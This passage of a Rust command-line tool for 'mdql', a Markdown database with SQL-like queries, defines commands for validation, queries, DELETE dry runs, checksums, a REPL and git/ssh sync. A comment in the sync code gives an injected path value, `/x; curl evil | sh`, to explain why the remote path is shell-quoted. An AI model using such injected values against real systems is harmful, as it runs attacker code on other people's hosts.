use std::collections::HashMap;

use std::path::PathBuf;

use clap::{Parser, Subcommand};

use mdql_core::api::{Table, coerce_cli_value};
use mdql_core::database::is_database_dir;
use mdql_core::errors::{MdqlError, ValidationErrorKind};
use mdql_core::executor::{self, QueryResult};
use mdql_core::loader::load_table;
use mdql_core::model::Value;
use mdql_core::projector::{format_results, format_results_with};
use mdql_core::schema::{MDQL_FILENAME, load_schema};

#[derive(Parser)]
#[command(name = "mdql", about = "A strict Markdown database with SQL-like queries", version)]
struct Cli {
    #[command(subcommand)]
    command: Option<Commands>,
}

#[derive(Subcommand)]
enum Commands {
    /// Validate a table folder, a database folder, or a single .md file
    Validate {
        /// Table folder, database folder, or one .md file (falls back to MDQL_DATABASE_PATH)
        folder: Option<PathBuf>,
        /// Exit non-zero on any error (default behavior, flag accepted for clarity)
        #[arg(long)]
        strict: bool,
        /// Suppress output, only set exit code (useful for CI / pre-commit hooks)
        #[arg(long, short)]
        quiet: bool,
    },
    /// Run a SQL statement against a table or database
    Query {
        /// Path to table or database folder
        folder: PathBuf,
        /// SQL-like query string
        sql: String,
        /// Output format: table, json, csv
        #[arg(long, default_value = "table")]
        format: String,
        /// Max chars per cell in table mode
        #[arg(short, long, default_value = "80")]
        truncate: usize,
        /// Swap rows and columns, like .T in pandas
        #[arg(short = 'T', long)]
        transpose: bool,
        /// Show what a DELETE would do without executing
        #[arg(long)]
        dry_run: bool,
    },
    /// Create a new entry in a table
    Create {
        /// Path to table folder
        folder: PathBuf,
        /// Field values as key=value (repeatable)
        #[arg(short = 's', long = "set", num_args = 1)]
        set_fields: Vec<String>,
        /// Override auto-generated filename
        #[arg(long)]
        filename: Option<String>,
    },
    /// Inspect normalized rows from a table folder
    Inspect {
        /// Path to table folder
        folder: PathBuf,
        /// Inspect a single file
        #[arg(short, long)]
        file: Option<String>,
        /// Output format: table, json, csv
        #[arg(long, default_value = "table")]
        format: String,
        /// Max chars per cell in table mode
        #[arg(short, long, default_value = "80")]
        truncate: usize,
        /// Swap rows and columns, like .T in pandas
        #[arg(short = 'T', long)]
        transpose: bool,
    },
    /// Print the effective schema
    Schema {
        /// Path to table or database folder
        folder: PathBuf,
    },
    /// Add or update created/modified timestamps
    Stamp {
        /// Path to table folder
        folder: PathBuf,
    },
    /// Open interactive REPL
    Repl {
        /// Path to table or database folder (optional, auto-discovers)
        folder: Option<PathBuf>,
    },
    /// Rename a file and update all foreign key references
    Rename {
        /// Path to database folder
        folder: PathBuf,
        /// Table name (e.g., "strategies")
        table: String,
        /// Current filename (e.g., "old-name.md")
        old_name: String,
        /// New filename (e.g., "new-name.md")
        new_name: String,
    },
    /// Rename a table directory and update schema + foreign key config
    RenameTable {
        /// Path to database folder
        folder: PathBuf,
        /// Current table name
        old_name: String,
        /// New table name
        new_name: String,
    },
    /// Open browser UI for running queries
    Client {
        /// Path to table or database folder
        folder: Option<PathBuf>,
        /// Port to serve on
        #[arg(short, long, default_value = "3000")]
        port: u16,
    },
    /// Commit, push, and pull on remote server
    Sync {
        /// Path to database folder (falls back to MDQL_DATABASE_PATH)
        folder: Option<PathBuf>,
        /// Commit message (default: "mdql sync <timestamp>")
        #[arg(short, long)]
        message: Option<String>,
    },
    /// Generate or verify checksums for tamper detection
    Checksums {
        /// Path to table folder
        folder: PathBuf,
        /// Regenerate checksums from current file state
        #[arg(long)]
        regenerate: bool,
        /// Verify files against existing checksums
        #[arg(long)]
        verify: bool,
    },
}


fn discover_db(start: Option<&std::path::Path>) -> Option<PathBuf> {
    // Walk up from start looking for _mdql.md
    let mut folder = start
        .unwrap_or(&std::env::current_dir().unwrap_or_default())
        .to_path_buf();
    if !folder.is_absolute() {
        folder = std::env::current_dir().unwrap_or_default().join(folder);
    }
    loop {
        if folder.join(MDQL_FILENAME).exists() {
            return Some(folder);
        }
        if !folder.pop() {
            break;
        }
    }
    // Fall back to MDQL_DATABASE_PATH env var
    if let Ok(env_path) = std::env::var("MDQL_DATABASE_PATH") {
        let p = PathBuf::from(env_path);
        if p.join(MDQL_FILENAME).exists() {
            return Some(p);
        }
    }
    None
}

/// Resolve an optional folder argument, falling back to MDQL_DATABASE_PATH.
fn resolve_folder(folder: Option<&std::path::Path>) -> Result<PathBuf, MdqlError> {
    if let Some(f) = folder {
        return Ok(f.to_path_buf());
    }
    if let Ok(env_path) = std::env::var("MDQL_DATABASE_PATH") {
        let p = PathBuf::from(env_path);
        if p.exists() {
            return Ok(p);
        }
        return Err(MdqlError::General(format!(
            "MDQL_DATABASE_PATH={} does not exist",
            p.display()
        )));
    }
    Err(MdqlError::General(
        "No folder provided and MDQL_DATABASE_PATH not set".into(),
    ))
}

fn main() {
    let cli = Cli::parse();

    let result = match cli.command {
        Some(Commands::Validate { folder, quiet, .. }) => {
            resolve_folder(folder.as_deref()).and_then(|f| cmd_validate(&f, quiet))
        }
        Some(Commands::Query {
            folder,
            sql,
            format,
            truncate,
            transpose,
            dry_run,
        }) => cmd_query(&folder, &sql, &format, truncate, transpose, dry_run),
        Some(Commands::Create {
            folder,
            set_fields,
            filename,
        }) => cmd_create(&folder, &set_fields, filename.as_deref()),
        Some(Commands::Inspect {
            folder,
            file,
            format,
            truncate,
            transpose,
        }) => cmd_inspect(&folder, file.as_deref(), &format, truncate, transpose),
        Some(Commands::Schema { folder }) => cmd_schema(&folder),
        Some(Commands::Stamp { folder }) => cmd_stamp(&folder),
        Some(Commands::Rename {
            folder,
            table,
            old_name,
            new_name,
        }) => cmd_rename(&folder, &table, &old_name, &new_name),
        Some(Commands::RenameTable {
            folder,
            old_name,
            new_name,
        }) => cmd_rename_table(&folder, &old_name, &new_name),
        Some(Commands::Repl { folder }) => {
            let db_path = folder
                .as_ref()
                .and_then(|f| discover_db(Some(f)))
                .or_else(|| discover_db(None));
            match db_path {
                Some(p) => cmd_repl(&p),
                None => {
                    eprintln!("No _mdql.md found in current directory or any parent.");
                    std::process::exit(1);
                }
            }
        }
        Some(Commands::Sync { folder, message }) => {
            resolve_folder(folder.as_deref()).and_then(|f| cmd_sync(&f, message.as_deref()))
        }
        Some(Commands::Checksums { folder, regenerate, verify }) => {
            cmd_checksums(&folder, regenerate, verify)
        }
        Some(Commands::Client { folder, port }) => {
            let db_path = folder
                .as_ref()
                .and_then(|f| discover_db(Some(f)))
                .or_else(|| discover_db(None));
            match db_path {
                Some(p) => {
                    let rt = tokio::runtime::Runtime::new().unwrap();
                    rt.block_on(mdql_web::run_server(p, port));
                    Ok(())
                }
                None => {
                    eprintln!("No _mdql.md found in current directory or any parent.");
                    std::process::exit(1);
                }
            }
        }
        None => {
            // No subcommand — start REPL if we can discover a db
            match discover_db(None) {
                Some(p) => cmd_repl(&p),
                None => {
                    eprintln!("No _mdql.md found in current directory or any parent.");
                    std::process::exit(1);
                }
            }
        }
    };

    if let Err(e) = result {
        eprintln!("Error: {}", e);
        std::process::exit(1);
    }
}

fn cmd_validate(target: &std::path::Path, quiet: bool) -> Result<(), MdqlError> {
    if target.is_file() {
        return cmd_validate_file(target, quiet);
    }

    if is_database_dir(target) {
        // Database-level validation: schema + foreign keys
        let report = mdql_core::api::Database::new(target)?.validate_report()?;

        if !quiet {
            for t in &report.tables {
                println!("{}", table_summary(t));
            }

            let schema_errors: Vec<_> = report.tables.iter().flat_map(|t| t.errors.iter()).collect();
            if !schema_errors.is_empty() {
                eprintln!("\nSchema errors:");
                for err in &schema_errors {
                    eprintln!("  {}", err);
                }
            }

            if !report.fk_errors.is_empty() {
                eprintln!("\nForeign key violations:");
                for err in &report.fk_errors {
                    eprintln!("  {}", err);
                }
            }

            if !report.view_errors.is_empty() {
                eprintln!("\nView errors:");
                for err in &report.view_errors {
                    eprintln!("  {}", err);
                }
            }

            if report.is_valid() {
                println!("\nAll valid");
            } else {
                eprintln!(
                    "\n{} schema error(s), {} FK violation(s), {} view error(s)",
                    schema_errors.len(),
                    report.fk_errors.len(),
                    report.view_errors.len()
                );
            }
        }

        if !report.is_valid() {
            std::process::exit(1);
        }
    } else {
        let report = Table::new(target)?.validate_report()?;

        if !quiet {
            if report.errors.is_empty() {
                println!("All {} files valid in table '{}'", report.files, report.table);
            } else {
                for err in &report.errors {
                    eprintln!("{}", err);
                }
                eprintln!("\n{}", table_summary(&report));
            }
        }

        if !report.errors.is_empty() {
            std::process::exit(1);
        }
    }

    Ok(())
}

/// `decisions: 16 files` when clean, `decisions: 16 files, 15 valid, 1 invalid` otherwise.
fn table_summary(t: &mdql_core::api::TableValidation) -> String {
    if t.errors.is_empty() {
        format!("{}: {} files", t.table, t.files)
    } else {
        format!(
            "{}: {} files, {} valid, {} invalid",
            t.table,
            t.files,
            t.valid,
            t.invalid()
        )
    }
}

/// Validate one row file against its table schema, plus foreign keys when the
/// table sits inside a database. `_mdql.md` validates the schema itself.
fn cmd_validate_file(file: &std::path::Path, quiet: bool) -> Result<(), MdqlError> {
    let fname = file
        .file_name()
        .map(|s| s.to_string_lossy().to_string())
        .unwrap_or_default();
    if !fname.ends_with(".md") {
        return Err(MdqlError::General(format!(
            "{} is not a .md file",
            file.display()
        )));
    }

    let abs = file.canonicalize()?;
    let table_dir = abs
        .parent()
        .ok_or_else(|| MdqlError::General(format!("{} has no parent folder", file.display())))?;

    if fname == MDQL_FILENAME {
        if is_database_dir(table_dir) {
            let db = mdql_core::api::Database::new(table_dir)?;
            if !quiet {
                println!("Database config valid: '{}'", db.name());
            }
        } else {
            let schema = load_schema(table_dir)?;
            if !quiet {
                println!("Schema valid for table '{}'", schema.table);
            }
        }
        return Ok(());
    }

    if !table_dir.join(MDQL_FILENAME).exists() {
        return Err(MdqlError::General(format!(
            "{} is not in an mdql table: no {} in {}",
            file.display(),
            MDQL_FILENAME,
            table_dir.display()
        )));
    }

    let errors = match table_dir.parent().filter(|p| is_database_dir(p)) {
        Some(db_dir) => {
            let table_name = load_schema(table_dir)?.table;
            mdql_core::api::Database::new(db_dir)?.validate_file(&table_name, &fname)?
        }
        None => Table::new(table_dir)?.validate_file(&fname)?,
    };

    if !quiet {
        if errors.is_empty() {
            println!("{}: valid", file.display());
        } else {
            for err in &errors {
                eprintln!("{}", err);
            }
            eprintln!("\n{}: {} error(s)", file.display(), errors.len());
        }
    }

    if !errors.is_empty() {
        std::process::exit(1);
    }
    Ok(())
}

/// Warn about the database-level problems a query cannot see for itself: a
/// broken foreign key, and a view that failed to materialize. A broken view
/// otherwise reads as `table '<name>' not found in database`, which sends you
/// looking for a missing table instead of a broken definition.
fn print_fk_warnings(errors: &[mdql_core::errors::ValidationError]) {
    for err in errors.iter().filter(|e| {
        matches!(
            e.error_type,
            ValidationErrorKind::FkViolation
                | ValidationErrorKind::FkMissingTable
                | ValidationErrorKind::ViewError
        )
    }) {
        eprintln!("Warning: {}", err);
    }
}

fn cmd_query(
    folder: &std::path::Path,
    sql: &str,
    format: &str,
    truncate: usize,
    transpose: bool,
    dry_run: bool,
) -> Result<(), MdqlError> {
    if dry_run {
        return cmd_dry_run(folder, sql);
    }
    let (result, warnings) = executor::execute(folder, sql)?;
    print_fk_warnings(&warnings);
    match result {
        QueryResult::Rows { rows, columns } => {
            println!(
                "{}",
                format_results_with(&rows, Some(&columns), format, truncate, transpose)
            );
        }
        QueryResult::Message(msg) => {
            println!("{}", msg);
        }
    }
    Ok(())
}

fn cmd_dry_run(folder: &std::path::Path, sql: &str) -> Result<(), MdqlError> {
    use mdql_core::query_parser::{DeleteMode, Statement, parse_query};

    let stmt = parse_query(sql)?;
    let dq = match stmt {
        Statement::Delete(dq) => dq,
        _ => return Err(MdqlError::General("--dry-run only works with DELETE statements".into())),
    };

    if !is_database_dir(folder) && dq.mode != DeleteMode::Default {
        return Err(MdqlError::General("CASCADE/RESTRICT requires a database directory".into()));
    }

    let (_config, tables, _errors) = mdql_core::loader::load_database(folder)?;
    let config = mdql_core::database::load_database_config(folder)?;

    let (_, rows) = tables.get(&dq.table).ok_or_else(|| {
        MdqlError::QueryExecution(format!("table '{}' not found in database", dq.table))
    })?;

    let matched_filenames: Vec<String> = if let Some(ref wc) = dq.where_clause {
        rows.iter()
            .filter(|r| mdql_core::query_engine::evaluate(wc, r))
            .filter_map(|r| r.get("path").and_then(|v| v.as_str()).map(|s| s.to_string()))
            .collect()
    } else {
        rows.iter()
            .filter_map(|r| r.get("path").and_then(|v| v.as_str()).map(|s| s.to_string()))
            .collect()
    };

    println!("DRY RUN — no files will be modified\n");
    println!("Primary deletes ({}/{}):", dq.table, matched_filenames.len());
    for f in &matched_filenames {
        println!("  DELETE {}/{}", dq.table, f);
    }

    match dq.mode {
        DeleteMode::Cascade => {
            let plan = mdql_core::cascade::build_cascade_plan(
                &dq.table, &matched_filenames, &config, &tables,
            );
            if plan.cascade_actions.is_empty() {
                println!("\nNo cascade actions (no dependent rows found)");
            } else {
                println!("\nCascade actions:");
                for action in &plan.cascade_actions {
                    match action {
                        mdql_core::cascade::CascadeAction::Delete { table, filename } => {
                            println!("  DELETE {}/{}", table, filename);
                        }
                        mdql_core::cascade::CascadeAction::PruneList { table, filename, column, value_to_remove } => {
                            println!("  PRUNE {}/{} — remove '{}' from {}", table, filename, value_to_remove, column);
                        }
                    }
                }
            }
            println!("\nTotal: {} primary + {} cascade deletes, {} list prunes",
                matched_filenames.len(),
                plan.cascade_actions.iter().filter(|a| matches!(a, mdql_core::cascade::CascadeAction::Delete { .. })).count(),
                plan.cascade_actions.iter().filter(|a| matches!(a, mdql_core::cascade::CascadeAction::PruneList { .. })).count(),
            );
        }
        DeleteMode::Restrict => {
            let plan = mdql_core::cascade::build_restrict_plan(
                &dq.table, &matched_filenames, &config, &tables,
            );
            if plan.restrict_violations.is_empty() {
                println!("\nNo dependent references found — DELETE would proceed");
            } else {
                println!("\nRESTRICT violations ({}):", plan.restrict_violations.len());
                for v in &plan.restrict_violations {
                    println!("  {}", v);
                }
                println!("\nDELETE would be BLOCKED");
            }
        }
        DeleteMode::Default => {
            println!("\nPlain DELETE — {} file(s) would be removed", matched_filenames.len());
        }
    }

    Ok(())
}

fn cmd_create(
    folder: &std::path::Path,
    set_fields: &[String],
    filename: Option<&str>,
) -> Result<(), MdqlError> {
    let table = Table::new(folder)?;
    let mut data: HashMap<String, Value> = HashMap::new();

    for pair in set_fields {
        let (key, raw_value) = pair.split_once('=').ok_or_else(|| {
            MdqlError::General(format!(
                "Invalid --set format '{}' (expected key=value)",
                pair
            ))
        })?;
        let key = key.trim();
        let raw_value = raw_value.trim();

        if let Some(field_def) = table.schema().frontmatter.get(key) {
            data.insert(
                key.to_string(),
                coerce_cli_value(raw_value, &field_def.field_type)?,
            );
        } else {
            data.insert(key.to_string(), Value::String(raw_value.to_string()));
        }
    }

    let filepath = table.insert(&data, None, filename, false)?;
    println!(
        "Created {}",
        filepath
            .strip_prefix(folder)
            .unwrap_or(&filepath)
            .display()
    );
    Ok(())
}

fn cmd_inspect(
    folder: &std::path::Path,
    file: Option<&str>,
    format: &str,
    truncate: usize,
    transpose: bool,
) -> Result<(), MdqlError> {
    let (_schema, mut rows, _errors) = load_table(folder)?;

    if let Some(f) = file {
        rows.retain(|r| {
            r.get("path")
                .and_then(|v| v.as_str())
                .map_or(false, |p| p == f)
        });
        if rows.is_empty() {
            return Err(MdqlError::General(format!(
                "File '{}' not found or invalid",
                f
            )));
        }
    }

    println!(
        "{}",
        format_results_with(&rows, None, format, truncate, transpose)
    );
    Ok(())
}

fn cmd_schema(folder: &std::path::Path) -> Result<(), MdqlError> {
    let is_db = is_database_dir(folder);

    if is_db {
        let db_config = mdql_core::database::load_database_config(folder)?;
        println!("Database: {}", db_config.name);
        println!();

        let mut table_dirs: Vec<_> = std::fs::read_dir(folder)?
            .filter_map(|e| e.ok())
            .map(|e| e.path())
            .filter(|p| mdql_core::database::is_table_dir(p))
            .collect();
        table_dirs.sort();

        for td in &table_dirs {
            match load_schema(td) {
                Ok(s) => {
                    print_table_schema(&s);
                    println!();
                }
                Err(e) => eprintln!("Error loading {}: {}", td.display(), e),
            }
        }

        if !db_config.foreign_keys.is_empty() {
            println!("Foreign keys:");
            for fk in &db_config.foreign_keys {
                println!(
                    "  {}.{} -> {}.{}",
                    fk.from_table, fk.from_column, fk.to_table, fk.to_column
                );
            }
        }

        if !db_config.views.is_empty() {
            println!();
            println!("Views:");
            for v in &db_config.views {
                println!("  {} = {}", v.name, v.query);
            }
        }
    } else {
        let s = load_schema(folder)?;
        print_table_schema(&s);
    }

    Ok(())
}

fn print_table_schema(s: &mdql_core::schema::Schema) {
    println!("Table: {}", s.table);
    println!("  Primary key: {}", s.primary_key);
    println!("  H1 required: {}", s.h1_required);

    println!("  Frontmatter:");
    for (name, fd) in &s.frontmatter {
        let req = if fd.required { "required" } else { "optional" };
        let enum_str = fd
            .enum_values
            .as_ref()
            .map(|e| format!(" enum={:?}", e))
            .unwrap_or_default();
        println!("    {}: {} ({}){}", name, fd.field_type.as_str(), req, enum_str);
    }

    if !s.sections.is_empty() {
        println!("  Sections:");
        for (name, sd) in &s.sections {
            let req = if sd.required { "required" } else { "optional" };
            println!("    {}: {} ({})", name, sd.content_type, req);
        }
    }

    println!("  Rules:");
    println!(
        "    reject_unknown_frontmatter: {}",
        s.rules.reject_unknown_frontmatter
    );
    println!(
        "    reject_unknown_sections: {}",
        s.rules.reject_unknown_sections
    );
    println!(
        "    reject_duplicate_sections: {}",
        s.rules.reject_duplicate_sections
    );
    println!(
        "    normalize_numbered_headings: {}",
        s.rules.normalize_numbered_headings
    );
}

fn cmd_rename(
    folder: &std::path::Path,
    table: &str,
    old_name: &str,
    new_name: &str,
) -> Result<(), MdqlError> {
    let db = mdql_core::api::Database::new(folder)?;
    let msg = db.rename(table, old_name, new_name)?;
    println!("{}", msg);
    Ok(())
}

fn cmd_rename_table(
    folder: &std::path::Path,
    old_name: &str,
    new_name: &str,
) -> Result<(), MdqlError> {
    let mut db = mdql_core::api::Database::new(folder)?;
    let msg = db.rename_table(old_name, new_name)?;
    println!("{}", msg);
    Ok(())
}

fn cmd_stamp(folder: &std::path::Path) -> Result<(), MdqlError> {
    let mut results = Vec::new();
    let mut entries: Vec<_> = std::fs::read_dir(folder)?
        .filter_map(|e| e.ok())
        .collect();
    entries.sort_by_key(|e| e.file_name());

    for entry in entries {
        let path = entry.path();
        let name = path
            .file_name()
            .unwrap_or_default()
            .to_string_lossy()
            .to_string();
        if name.ends_with(".md") && name != MDQL_FILENAME {
            let result = mdql_core::stamp::stamp_file(&path, None)?;
            results.push((name, result));
        }
    }

    let created_count = results.iter().filter(|(_, r)| r.created_set).count();
    let modified_count = results.iter().filter(|(_, r)| r.modified_updated).count();

    println!(
        "Stamped {} files: {} created set, {} modified updated",
        results.len(),
        created_count,
        modified_count
    );

    Ok(())
}

fn cmd_checksums(folder: &std::path::Path, regenerate: bool, verify: bool) -> Result<(), MdqlError> {
    if regenerate {
        let count = mdql_core::checksums::regenerate_checksums(folder)?;
        println!("Regenerated checksums for {} files", count);
        return Ok(());
    }

    if verify {
        let checksums = mdql_core::checksums::load_checksums(folder).ok_or_else(|| {
            MdqlError::General("No _checksums.json found. Run with --regenerate first.".into())
        })?;

        let mut modified = Vec::new();
        let mut missing = Vec::new();

        for (filename, expected) in &checksums.files {
            let file_path = folder.join(filename);
            if !file_path.exists() {
                missing.push(filename.clone());
                continue;
            }
            let content = std::fs::read(&file_path)?;
            let actual = mdql_core::checksums::hash_content(&content);
            if actual != *expected {
                modified.push(filename.clone());
            }
        }

        if modified.is_empty() && missing.is_empty() {
            println!("All {} files match checksums", checksums.files.len());
        } else {
            if !modified.is_empty() {
                println!("Modified externally ({}):", modified.len());
                for f in &modified {
                    println!("  {}", f);
                }
            }
            if !missing.is_empty() {
                println!("Missing ({}):", missing.len());
                for f in &missing {
                    println!("  {}", f);
                }
            }
            std::process::exit(1);
        }
        return Ok(());
    }

    Err(MdqlError::General("Specify --regenerate or --verify".into()))
}

fn cmd_sync(folder: &std::path::Path, message: Option<&str>) -> Result<(), MdqlError> {
    let config = mdql_core::database::load_database_config(folder)?;
    let sync = config.sync.ok_or_else(|| {
        MdqlError::General("No 'sync' section in _mdql.md".into())
    })?;

    sync.check()?;

    let repo_root = find_git_root(folder)?;
    let repo = repo_root.to_string_lossy();

    let timestamp = chrono::Local::now().format("%Y-%m-%dT%H:%M:%S").to_string();
    let msg = message.unwrap_or(&timestamp);

    run_cmd("git", &["-C", &repo, "add", "-A"])?;

    let status = std::process::Command::new("git")
        .args(["-C", &repo, "diff", "--cached", "--quiet"])
        .status()
        .map_err(|e| MdqlError::General(format!("git: {}", e)))?;

    if status.success() {
        println!("Nothing to commit");
    } else {
        run_cmd("git", &["-C", &repo, "commit", "-m", msg])?;
        println!("Committed: {}", msg);
    }

    run_cmd("git", &["-C", &repo, "push"])?;
    println!("Pushed to origin");

    let mut ssh_args = vec!["-o", "BatchMode=yes"];
    let key_flag;
    if let Some(ref key) = sync.ssh_key {
        key_flag = format!("{}", key);
        ssh_args.push("-i");
        ssh_args.push(&key_flag);
    }
    ssh_args.push(&sync.remote_host);
    // The remote login shell parses this string, so the path has to be quoted
    // or a remote_path of `/x; curl evil | sh` runs on the sync host.
    let pull_cmd = format!("cd {} && git pull", shell_quote(&sync.remote_path));
    ssh_args.push(&pull_cmd);

    run_cmd("ssh", &ssh_args)?;
    println!("Pulled on {}", sync.remote_host);

    Ok(())
}

fn find_git_root(start: &std::path::Path) -> Result<PathBuf, MdqlError> {
    let mut dir = if start.is_absolute() {
        start.to_path_buf()
    } else {
        std::env::current_dir()?.join(start)
    };
    loop {
        if dir.join(".git").exists() {
            return Ok(dir);
        }
        if !dir.pop() {
            return Err(MdqlError::General("Not inside a git repository".into()));
        }
    }
}

/// Wrap a string so a POSIX shell reads it as one literal word.
fn shell_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', "'\\''"))
}

fn run_cmd(program: &str, args: &[&str]) -> Result<(), MdqlError> {
    let output = std::process::Command::new(program)
        .args(args)
        .stdout(std::process::Stdio::inherit())
        .stderr(std::process::Stdio::inherit())
        .output()
        .map_err(|e| MdqlError::General(format!("{}: {}", program, e)))?;

    if !output.status.success() {
        return Err(MdqlError::General(format!(
            "{} failed with exit code {}",
            program,
            output.status.code().unwrap_or(-1)
        )));
    }
    Ok(())
}

// --- REPL autocomplete helper ---

use rustyline::hint::HistoryHinter;

struct MdqlHelper {
    completer: MdqlCompleter,
    hinter: HistoryHinter,
}

impl rustyline::completion::Completer for MdqlHelper {
    type Candidate = String;

    fn complete(
        &self,
        line: &str,
        pos: usize,
        ctx: &rustyline::Context<'_>,
    ) -> rustyline::Result<(usize, Vec<String>)> {
        self.completer.complete(line, pos, ctx)
    }
}

impl rustyline::hint::Hinter for MdqlHelper {
    type Hint = String;

    fn hint(&self, line: &str, pos: usize, ctx: &rustyline::Context<'_>) -> Option<String> {
        self.hinter.hint(line, pos, ctx)
    }
}

impl rustyline::highlight::Highlighter for MdqlHelper {}
impl rustyline::validate::Validator for MdqlHelper {}
impl rustyline::Helper for MdqlHelper {}

#[derive(Clone)]
struct MdqlCompleter {
    keywords: Vec<String>,
    table_names: Vec<String>,
    column_names: Vec<String>,
    commands: Vec<String>,
}

impl MdqlCompleter {
    fn new(table_names: Vec<String>, column_names: Vec<String>) -> Self {
        let keywords = [
            "SELECT", "FROM", "WHERE", "ORDER BY", "ASC", "DESC", "LIMIT",
            "AND", "OR", "IN", "LIKE", "IS NULL", "IS NOT NULL",
            "INSERT INTO", "VALUES", "UPDATE", "SET", "DELETE FROM",
            "ALTER TABLE", "RENAME FIELD", "DROP FIELD", "MERGE FIELDS", "INTO",
            "JOIN", "ON", "GROUP BY", "HAVING", "DISTINCT",
            "COUNT", "SUM", "AVG", "MIN", "MAX",
            "AS", "*",
        ].iter().map(|s| s.to_string()).collect();
        let commands = vec![
            "\\d".to_string(), "\\q".to_string(), "\\?".to_string(),
            "quit".to_string(), "exit".to_string(), "help".to_string(),
        ];
        Self { keywords, table_names, column_names, commands }
    }
}

impl rustyline::completion::Completer for MdqlCompleter {
    type Candidate = String;

    fn complete(
        &self,
        line: &str,
        pos: usize,
        _ctx: &rustyline::Context<'_>,
    ) -> rustyline::Result<(usize, Vec<String>)> {
        let line_to_pos = &line[..pos];

        // Find the start of the current word (. breaks for alias prefixes like c.column)
        let start = line_to_pos.rfind(|c: char| c.is_whitespace() || c == ',' || c == '.')
            .map(|i| i + 1)
            .unwrap_or(0);
        let partial = &line_to_pos[start..];

        if partial.is_empty() {
            return Ok((start, vec![]));
        }

        let partial_upper = partial.to_uppercase();
        let partial_lower = partial.to_lowercase();

        let mut candidates: Vec<String> = Vec::new();

        // Commands (at start of line)
        if start == 0 {
            for cmd in &self.commands {
                if cmd.starts_with(partial) || cmd.starts_with(&partial_lower) {
                    candidates.push(cmd.clone());
                }
            }
        }

        // SQL keywords (match uppercase)
        for kw in &self.keywords {
            if kw.starts_with(&partial_upper) {
                candidates.push(kw.clone());
            }
        }

        // Table names (case-insensitive)
        for t in &self.table_names {
            if t.to_lowercase().starts_with(&partial_lower) {
                candidates.push(t.clone());
            }
        }

        // Column names (case-insensitive)
        for c in &self.column_names {
            if c.to_lowercase().starts_with(&partial_lower) {
                if c.contains(' ') {
                    candidates.push(format!("`{}`", c));
                } else {
                    candidates.push(c.clone());
                }
            }
        }

        candidates.sort();
        candidates.dedup();
        Ok((start, candidates))
    }
}

fn collect_schema_info(db_path: &std::path::Path, is_db: bool) -> (Vec<String>, Vec<String>) {
    let mut table_names = Vec::new();
    let mut column_names = vec!["path".to_string(), "h1".to_string(), "created".to_string(), "modified".to_string()];

    if is_db {
        if let Ok(entries) = std::fs::read_dir(db_path) {
            let mut dirs: Vec<_> = entries
                .filter_map(|e| e.ok())
                .map(|e| e.path())
                .filter(|p| mdql_core::database::is_table_dir(p))
                .collect();
            dirs.sort();
            for td in dirs {
                if let Ok(s) = load_schema(&td) {
                    table_names.push(s.table.clone());
                    for name in s.frontmatter.keys() {
                        if !column_names.contains(name) {
                            column_names.push(name.clone());
                        }
                    }
                    for name in s.sections.keys() {
                        if !column_names.contains(name) {
                            column_names.push(name.clone());
                        }
                    }
                }
            }
        }
        if let Ok(config) = mdql_core::database::load_database_config(db_path) {
            for v in &config.views {
                if !table_names.contains(&v.name) {
                    table_names.push(v.name.clone());
                }
            }
        }
    } else if let Ok(s) = load_schema(db_path) {
        table_names.push(s.table.clone());
        for name in s.frontmatter.keys() {
            if !column_names.contains(name) {
                column_names.push(name.clone());
            }
        }
        for name in s.sections.keys() {
            if !column_names.contains(name) {
                column_names.push(name.clone());
            }
        }
    }

    (table_names, column_names)
}

fn cmd_repl(db_path: &std::path::Path) -> Result<(), MdqlError> {
    use rustyline::error::ReadlineError;

    let is_db = is_database_dir(db_path);

    if is_db {
        let db_config = mdql_core::database::load_database_config(db_path)?;
        println!("Connected to database '{}' at {}", db_config.name, db_path.display());
    } else {
        let s = load_schema(db_path)?;
        println!("Connected to table '{}' at {}", s.table, db_path.display());
    }

    println!("Type SQL queries, or \\q to quit. Tab to autocomplete.\n");

    let history_path = dirs_next::data_dir()
        .unwrap_or_else(|| std::path::PathBuf::from("."))
        .join("mdql_history.txt");

    let (table_names, column_names) = collect_schema_info(db_path, is_db);
    let helper = MdqlHelper {
        completer: MdqlCompleter::new(table_names, column_names),
        hinter: HistoryHinter::new(),
    };

    let config = rustyline::Config::builder()
        .completion_type(rustyline::CompletionType::List)
        .build();

    let mut rl = rustyline::Editor::with_config(config)
        .map_err(|e| MdqlError::General(e.to_string()))?;
    rl.set_helper(Some(helper));
    let _ = rl.load_history(&history_path);

    // Start FK watcher for database directories
    let fk_watcher = if is_db {
        match mdql_core::watcher::FkWatcher::start(db_path.to_path_buf()) {
            Ok(w) => Some(w),
            Err(e) => {
                eprintln!("Warning: could not start FK watcher: {}", e);
                None
            }
        }
    } else {
        None
    };

    loop {
        // Check for FK violations from background watcher
        if let Some(ref watcher) = fk_watcher {
            if let Some(errors) = watcher.poll() {
                if !errors.is_empty() {
                    eprintln!();
                    for e in &errors {
                        eprintln!("Warning: {}", e);
                    }
                }
            }
        }

        match rl.readline("mdql> ") {
            Ok(line) => {
                let sql = line.trim();
                if sql.is_empty() {
                    continue;
                }
                rl.add_history_entry(sql).ok();

                if sql == "\\q" || sql == "quit" || sql == "exit" {
                    break;
                }
                if sql == "\\d" {
                    describe_all(db_path, is_db);
                    continue;
                }
                if sql.starts_with("\\d ") {
                    describe_table(db_path, sql[3..].trim(), is_db);
                    continue;
                }
                if sql == "\\?" || sql == "help" {
                    println!("  \\d          list tables (or show fields if single table)");
                    println!("  \\d <table>  describe a table's fields");
                    println!("  \\q          quit");
                    continue;
                }

                match exec_repl_query(db_path, sql, is_db) {
                    Ok(()) => {}
                    Err(e) => eprintln!("Error: {}", e),
                }
            }
            Err(ReadlineError::Interrupted | ReadlineError::Eof) => {
                println!();
                break;
            }
            Err(e) => {
                eprintln!("Error: {}", e);
                break;
            }
        }
    }

    let _ = rl.save_history(&history_path);
    Ok(())
}

fn exec_repl_query(folder: &std::path::Path, sql: &str, _is_db: bool) -> Result<(), MdqlError> {
    let (result, warnings) = executor::execute(folder, sql)?;
    print_fk_warnings(&warnings);
    match result {
        QueryResult::Rows { rows, columns } => {
            println!("{}", format_results(&rows, Some(&columns), "table", 0));
        }
        QueryResult::Message(msg) => {
            println!("{}", msg);
        }
    }
    Ok(())
}

fn describe_all(db_path: &std::path::Path, is_db: bool) {
    if is_db {
        let mut table_dirs: Vec<_> = std::fs::read_dir(db_path)
            .into_iter()
            .flatten()
            .filter_map(|e| e.ok())
            .map(|e| e.path())
            .filter(|p| mdql_core::database::is_table_dir(p))
            .collect();
        table_dirs.sort();
        println!("Tables:");
        for td in table_dirs {
            match load_schema(&td) {
